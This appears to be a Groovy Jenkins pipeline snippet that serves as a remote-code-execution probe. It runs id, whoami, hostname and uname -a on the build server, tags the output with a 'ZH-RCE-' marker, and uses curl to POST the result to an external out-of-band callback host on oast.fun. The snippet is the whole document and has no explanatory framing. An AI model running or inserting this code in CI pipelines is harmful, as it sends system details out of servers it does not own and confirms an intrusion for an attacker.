def marker = 'ZH-RCE-' + UUID.randomUUID().toString()
def out = sh(returnStdout: true, script: "id;whoami;hostname;uname -a;echo ${marker}")
writeFile file: 'rce-out.txt', text: out
def resp = sh(returnStdout: true, script: "curl -s -m 30 -X POST --data-binary @rce-out.txt http://dchh04rbh7frh8cre3i0gkdun6knbq4ky.oast.fun/rce")
echo "MARKER=${marker}\n${out}\n${resp}"
